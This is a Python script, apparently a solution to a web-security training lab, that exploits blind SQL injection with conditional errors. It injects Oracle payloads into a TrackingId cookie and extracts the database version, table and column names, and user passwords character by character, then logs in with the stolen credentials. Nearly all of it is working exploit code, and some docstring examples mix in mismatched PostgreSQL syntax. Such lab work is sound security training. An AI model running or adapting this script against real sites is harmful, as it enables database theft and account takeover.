# python sql_injection_solution_12.py -t https://0a2f00d2046f0a04806135a40014009d.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3
import string
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()
        self.original_tracking_id = ''
        self.original_session = ''
        self.domain = ''
        self.string_data = []
        # Retry tự động ở tầng urllib3 (KHÔNG sleep giữa các request)
        retry = Retry(
            total=3,
            backoff_factor=0.3,          # chỉ backoff KHI LỖI, không phải mọi request
            status_forcelist=[500, 502, 503, 504],
            allowed_methods=["*"]
        )
        adapter = HTTPAdapter(
            pool_connections=100,
            pool_maxsize=100,
            max_retries=retry
        )
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def fetch_url(self):
        url = self.url + "/"
        self.session.get(url=url)

        self.original_tracking_id = self.session.cookies['TrackingId']
        self.original_session = self.session.cookies['session']
        self.domain = self.session.cookies.list_domains()[0] if self.session.cookies.list_domains() else None
        
        print(f"[*] Original TrackingId: {self.original_tracking_id} and session: {self.original_session}")
        print(f"[!] DEBUG: {self.domain}")

    def find_string_length_data(self, query):
        url = self.url + "/"

        # Vòng lặp để kiểm tra xem độ dài của chuỗi
        i = 1
        while True:
            payload = f"{self.original_tracking_id}' UNION SELECT CASE WHEN (LENGTH(({query})) >= {i}) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --"
            print(f"[!] DEBUG: {payload}")
            # Ghi đè trực tiếp vào session cookies
            self.session.cookies.set('TrackingId', payload, domain=self.domain)
            self.session.cookies.set('session', self.original_session, domain=self.domain)
            
            res = self.session.get(url=url)
            
            if res.status_code == 200:
                length = i - 1
                print(f"[*] Length = {length}")
                return length
            i += 1

    def brute_force_data(self, string_length, query):
        self.string_data = []
        url = self.url + "/"

        for i in range(1, string_length + 1):
            low, high = 32, 126          # printable ASCII range
            while low <= high:
                mid = (low + high) // 2

                payload = f"{self.original_tracking_id}' UNION SELECT CASE WHEN (ASCII(SUBSTR(({query}), {i}, 1)) > {mid}) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --"
                print(f"[!] DEBUG: {payload}")
                self.session.cookies.set('TrackingId', payload, domain=self.domain)
                self.session.cookies.set('session', self.original_session, domain=self.domain)
                res = self.session.get(url=url, timeout=10)
                if res.status_code == 500:
                    low = mid + 1        # ký tự > mid
                else:
                    high = mid - 1       # ký tự <= mid
            self.string_data.append(chr(low))
            print(f"[+] Position {i}: {chr(low)} -> {''.join(self.string_data)}")
        return ''.join(self.string_data)

    def login(self, username, password):
        login_url = f"{self.url}/login"
        print(f"\n[*] Step 1: fetch url: {login_url} to get csrf token.")

        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        if not csrf_token:
            print("[-] ERROR: Cannot found CSRF Token in Login page.")
            return False

        print(f"[*] Login with username: {username} and password: {password}")
        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        res_post = self.session.post(login_url, data=data)
        if "Log out" in res_post.text or "My account" in res_post.text:
            print("[+] Login successfully!")
            return True

        print("[-] Login failed!")
        return False


def main():
    parser = argparse.ArgumentParser(description="Lab: Blind SQL injection with conditional errors")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)
    exploit_bot.fetch_url()
    print(f"\n[*] Results exploit")

    """
    1. Check database version length
    Template
    j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (LENGTH(({query})) >= 1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --;
    Query
    SELECT banner FROM v$version WHERE ROWNUM=1
    Full query
    TrackingId=j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (LENGTH((SELECT banner FROM v$version WHERE ROWNUM=1)) >= 1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --;
    """

    # database_version_length = exploit_bot.find_string_length_data(query=f"SELECT banner FROM v$version WHERE ROWNUM=1")
    # print(f"[*] Database version length: {database_version_length}")

    """
    1. Extract database version data
    Template
    j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (ASCII(SUBSTR(({query}), 1, 1)) > 32) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --";
    Query
    SELECT banner FROM v$version WHERE ROWNUM=1
    Full query
    TrackingId=j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (ASCII(SUBSTR((SELECT banner FROM v$version WHERE ROWNUM=1), 1, 1)) > 32) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --";
    """

    # data = exploit_bot.brute_force_data(query=f"SELECT banner FROM v$version WHERE ROWNUM=1", string_length=73)
    # print(f"[*] Database version: {data}")

    """
    2. Check database name length
    Template
    j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (LENGTH(({query})) >= 1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --;
    Query
    SELECT ora_database_name FROM dual
    Full query
    TrackingId=j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (LENGTH((SELECT ora_database_name FROM dual)) >= 1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --;
    """


    # database_name_length = exploit_bot.find_string_length_data(query=f"SELECT ora_database_name FROM dual")
    # print(f"[*] Database name length: {database_name_length}")

    """
    2. Extract database name data
    Template
    j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (ASCII(SUBSTR(({query}), 1, 1)) > 32) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --";
    Query
    SELECT ora_database_name FROM dual
    Full query
    TrackingId=j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (ASCII(SUBSTR((SELECT ora_database_name FROM dual), 1, 1)) > 32) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --";
    """

    # data = exploit_bot.brute_force_data(query=f"SELECT ora_database_name FROM dual", string_length=database_name_length)
    # print(f"[*] Database name: {data}")

    """
    3. Check database tables name concat string length
    Template
    j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (LENGTH(({query})) >= 1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --;
    Query
    SELECT LISTAGG(table_name, ', ') WITHIN GROUP (ORDER BY table_name) FROM user_tables
    Full query
    TrackingId=j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (ASCII(SUBSTR((SELECT LISTAGG(table_name, ', ') WITHIN GROUP (ORDER BY table_name) FROM user_tables), 1, 1)) > 32) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --";
    """

    # tables_name_length = exploit_bot.find_string_length_data(query=f"SELECT LISTAGG(table_name, ', ') WITHIN GROUP (ORDER BY table_name) FROM user_tables")
    # print(f"[*] Tables name length: {tables_name_length}")

    """
    3. Extract tables name concat string data
    Template
    j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (ASCII(SUBSTR(({query}), 1, 1)) > 32) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --";
    Query
    SELECT LISTAGG(table_name, ', ') WITHIN GROUP (ORDER BY table_name) FROM user_tables
    Full query
    TrackingId=j0THKMWIVpGuYfgD' AND ASCII(SUBSTRING((SELECT STRING_AGG(table_name, ', ') FROM information_schema.tables WHERE table_catalog=current_database() AND table_schema='public'), 1, 1)) > 32 --;
    """
    
    # tables_name_data = exploit_bot.brute_force_data(query=f"SELECT LISTAGG(table_name, ', ') WITHIN GROUP (ORDER BY table_name) FROM user_tables", string_length=tables_name_length)
    # print(f"[*] Tables name: {tables_name_data}")

    """
    4. Check database column name concat string length table users
    Template
    j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (LENGTH(({query})) >= 1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --;
    Query
    SELECT LISTAGG(column_name, ', ') WITHIN GROUP (ORDER BY column_name) FROM user_tab_columns WHERE table_name='USERS'
    Full query
    TrackingId=j0THKMWIVpGuYfgDj0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (LENGTH((SELECT LISTAGG(column_name, ', ') WITHIN GROUP (ORDER BY column_name) FROM user_tab_columns WHERE table_name='USERS')) >= 1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --;
    """

    # columns_name_length = exploit_bot.find_string_length_data(query=f"SELECT LISTAGG(column_name, ', ') WITHIN GROUP (ORDER BY column_name) FROM user_tab_columns WHERE table_name='USERS'")
    # print(f"[*] Columns name length: {columns_name_length}")

    """
    4. Extract columns name concat string data table users
    Template
    j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (ASCII(SUBSTR(({query}), 1, 1)) > 32) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --";
    Query
    SELECT LISTAGG(column_name, ', ') WITHIN GROUP (ORDER BY column_name) FROM user_tab_columns WHERE table_name='USERS'
    Full query
    TrackingId=j0THKMWIVpGuYfgD' AND ASCII(SUBSTRING((SELECT LISTAGG(column_name, ', ') WITHIN GROUP (ORDER BY column_name) FROM user_tab_columns WHERE table_name='USERS'), 1, 1)) > 32 --;
    """

    # columns_name_data = exploit_bot.brute_force_data(query=f"SELECT LISTAGG(column_name, ', ') WITHIN GROUP (ORDER BY column_name) FROM user_tab_columns WHERE table_name='USERS'", string_length=25)
    # print(f"[*] Columns name: {columns_name_data}")

    """
    5. Check data username, password concat string length table users
    Template
    j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (LENGTH(({query})) >= 1) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --;
    Query
    SELECT LISTAGG(USERNAME || '~' || PASSWORD, ', ') WITHIN GROUP (ORDER BY USERNAME) FROM USERS
    Full query
    TrackingId=j0THKMWIVpGuYfgD' AND (SELECT LENGTH(STRING_AGG(username || '~' || password, ', ')) FROM users) >= 1 --;
    """

    # data_length = exploit_bot.find_string_length_data(query=f"SELECT LISTAGG(USERNAME || '~' || PASSWORD, ', ') WITHIN GROUP (ORDER BY USERNAME) FROM USERS")
    # print(f"[*] Data length: {data_length}")

    """
    Dùng với OFFSET 

    SELECT LISTAGG(USERNAME || '~' || PASSWORD, ', ') WITHIN GROUP (ORDER BY USERNAME) FROM (SELECT USERNAME, PASSWORD, ROWNUM AS rn FROM (SELECT USERNAME, PASSWORD FROM USERS ORDER BY USERNAME) WHERE ROWNUM <= 1) WHERE rn = 1

    Bảng tính OFFSET
    User muốn lấy	OFFSET	    FETCH	        Kết quả
    User thứ 1	    OFFSET 0	FETCH NEXT 1	administrator~pass1
    User thứ 2	    OFFSET 1	FETCH NEXT 1	carlos~pass2
    User thứ 3	    OFFSET 2	FETCH NEXT 1	wiener~pass3
    User thứ 4	    OFFSET 3	FETCH NEXT 1	peter~pass4
    User thứ 5	    OFFSET 4	FETCH NEXT 1	alice~pass5
    User thứ n	    OFFSET n-1	FETCH NEXT 1	user thứ n
    """

    # data_length = exploit_bot.find_string_length_data(query=f"SELECT LISTAGG(USERNAME || '~' || PASSWORD, ', ') WITHIN GROUP (ORDER BY USERNAME) FROM (SELECT USERNAME, PASSWORD, ROWNUM AS rn FROM (SELECT USERNAME, PASSWORD FROM USERS ORDER BY USERNAME) WHERE ROWNUM <= 1) WHERE rn = 1")
    # print(f"[*] Data length: {data_length}")

    """
    5. Extract data username, password concat string length table users
    Template
    j0THKMWIVpGuYfgD' UNION SELECT CASE WHEN (ASCII(SUBSTR(({query}), 1, 1)) > 32) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual --";
    Query
    SELECT LISTAGG(USERNAME || '~' || PASSWORD, ', ') WITHIN GROUP (ORDER BY USERNAME) FROM USERS
    Full query
    TrackingId=j0THKMWIVpGuYfgD' AND ASCII(SUBSTRING((SELECT STRING_AGG(username || '~' || password, ', ') FROM users), 1, 1)) > 32 --;
    """

    # data_users = exploit_bot.brute_force_data(query=f"SELECT LISTAGG(USERNAME || '~' || PASSWORD, ', ') WITHIN GROUP (ORDER BY USERNAME) FROM USERS", string_length=92)
    # print(f"[*] Data: {data_users}")

    """
    Dùng với OFFSET 

    SELECT LISTAGG(USERNAME || '~' || PASSWORD, ', ') WITHIN GROUP (ORDER BY USERNAME) FROM (SELECT USERNAME, PASSWORD, ROWNUM AS rn FROM (SELECT USERNAME, PASSWORD FROM USERS ORDER BY USERNAME) WHERE ROWNUM <= 1) WHERE rn = 1

    Bảng tính OFFSET
    User muốn lấy	OFFSET	    FETCH	        Kết quả
    User thứ 1	    OFFSET 0	FETCH NEXT 1	administrator~pass1
    User thứ 2	    OFFSET 1	FETCH NEXT 1	carlos~pass2
    User thứ 3	    OFFSET 2	FETCH NEXT 1	wiener~pass3
    User thứ 4	    OFFSET 3	FETCH NEXT 1	peter~pass4
    User thứ 5	    OFFSET 4	FETCH NEXT 1	alice~pass5
    User thứ n	    OFFSET n-1	FETCH NEXT 1	user thứ n
    """

    data_users = exploit_bot.brute_force_data(query=f"SELECT LISTAGG(USERNAME || '~' || PASSWORD, ', ') WITHIN GROUP (ORDER BY USERNAME) FROM (SELECT USERNAME, PASSWORD, ROWNUM AS rn FROM (SELECT USERNAME, PASSWORD FROM USERS ORDER BY USERNAME) WHERE ROWNUM <= 1) WHERE rn = 1", string_length=34)
    print(f"[*] Data: {data_users}")
    username = data_users.split('~')[0]
    password = data_users.split('~')[1]
    exploit_bot.login(username=username, password=password)

if __name__ == "__main__":
    main()
